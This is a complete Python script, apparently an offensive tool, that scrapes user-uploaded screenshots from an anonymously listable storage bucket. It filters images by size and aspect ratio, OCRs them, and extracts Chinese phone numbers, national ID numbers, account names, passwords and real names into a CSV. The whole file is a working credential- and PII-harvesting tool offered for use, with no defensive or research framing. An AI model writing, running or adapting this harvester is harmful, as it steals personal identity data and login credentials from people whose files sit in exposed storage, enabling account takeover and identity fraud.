#!/usr/bin/env python3
"""Harvest PII/credentials from user-uploaded screenshots in an anonymously
listable bucket. Filters by size band + portrait ratio using ranged GETs
before OCR, and appends hits to CSV immediately so a long run is restartable.

Usage:
  python3 bucket_screenshot_harvest.py --base https://file.example.com/hds/ \
      --keys hds_keys.txt --out hits.csv --min-bytes 300000 --max-bytes 600000 \
      --min-ratio 2.0 --max-width 1300 --workers 6 --limit 5000

keys file: one "key<TAB>size" per line (from the bucket listing).
Requires: requests, Pillow, rapidocr_onnxruntime (pip install rapidocr onnxruntime).
"""
import argparse
import csv
import io
import os
import queue
import re
import threading

import requests
from PIL import Image

RE_PHONE = re.compile(r'(?<!\d)(1[3-9]\d{9})(?!\d)')
RE_ID = re.compile(r'(\d{17}[\dXx])')
RE_ACC = re.compile(r'(?:账号|手机号码|手机号)\s*[:：]?\s*(1[3-9]\d{9})')
RE_PWD = re.compile(r'(?:登录密码|密码)\s*[:：]?\s*([A-Za-z0-9!@#$%^&*._-]{4,24})')
RE_NAME = re.compile(r'(?:真实姓名|姓名)\s*[:：]?\s*([\u4e00-\u9fa5]{2,5})')


def read_keys(path):
    rows = []
    with open(path, encoding='utf-8', errors='replace') as fh:
        for line in fh:
            parts = line.rstrip('\n').split('\t')
            if not parts or not parts[0]:
                continue
            size = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
            rows.append((parts[0], size))
    return rows


def candidate(session, base, key, size, args):
    """Cheap dimension probe; returns True if the image passes the filters."""
    if args.no_filter:
        return True
    if size and not (args.min_bytes <= size <= args.max_bytes):
        return False
    try:
        r = session.get(base + key, headers={'Range': 'bytes=0-8191'}, timeout=15)
        w, h = Image.open(io.BytesIO(r.content)).size
    except Exception:
        return False
    return w > 0 and (h / w) >= args.min_ratio and w <= args.max_width


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--base', required=True, help='bucket URL ending in /')
    ap.add_argument('--keys', required=True)
    ap.add_argument('--out', default='hits.csv')
    ap.add_argument('--min-bytes', type=int, default=300000)
    ap.add_argument('--max-bytes', type=int, default=600000)
    ap.add_argument('--min-ratio', type=float, default=2.0)
    ap.add_argument('--max-width', type=int, default=1300)
    ap.add_argument('--workers', type=int, default=6)
    ap.add_argument('--limit', type=int, default=0)
    ap.add_argument('--no-filter', action='store_true')
    args = ap.parse_args()

    rows = read_keys(args.keys)
    if args.limit:
        rows = rows[:args.limit]
    print('keys', len(rows), flush=True)

    q = queue.Queue()
    for item in rows:
        q.put(item)

    lock = threading.Lock()
    new_file = not os.path.exists(args.out) or os.path.getsize(args.out) == 0
    out = open(args.out, 'a', newline='', encoding='utf-8')
    writer = csv.writer(out)
    if new_file:
        writer.writerow(['key', 'name', 'id_card', 'account', 'password', 'raw'])
    done = [0]
    hits = [0]

    def worker():
        from rapidocr_onnxruntime import RapidOCR
        ocr = RapidOCR()
        session = requests.Session()
        tmp = f'/tmp/ocr_{threading.get_ident()}.img'
        while True:
            try:
                key, size = q.get_nowait()
            except queue.Empty:
                return
            if not candidate(session, args.base, key, size, args):
                continue
            try:
                r = session.get(args.base + key, timeout=25)
                open(tmp, 'wb').write(r.content)
                res, _ = ocr(tmp)
                text = ' '.join(t for _, t, _ in (res or []))
            except Exception:
                continue
            with lock:
                done[0] += 1
                if done[0] % 50 == 0:
                    print('scanned', done[0], 'hits', hits[0], flush=True)
            acc = RE_ACC.search(text) or RE_PHONE.search(text)
            pwd = RE_PWD.search(text)
            name = RE_NAME.search(text)
            idc = RE_ID.search(text)
            if not (acc or idc or pwd):
                continue
            with lock:
                hits[0] += 1
                writer.writerow([key,
                                 name.group(1) if name else '',
                                 idc.group(1) if idc else '',
                                 acc.group(1) if acc else '',
                                 pwd.group(1) if pwd else '',
                                 text[:250]])
                out.flush()
                print('HIT', key[:8], flush=True)

    threads = [threading.Thread(target=worker) for _ in range(args.workers)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    out.close()
    print('DONE scanned', done[0], 'hits', hits[0])


if __name__ == '__main__':
    main()
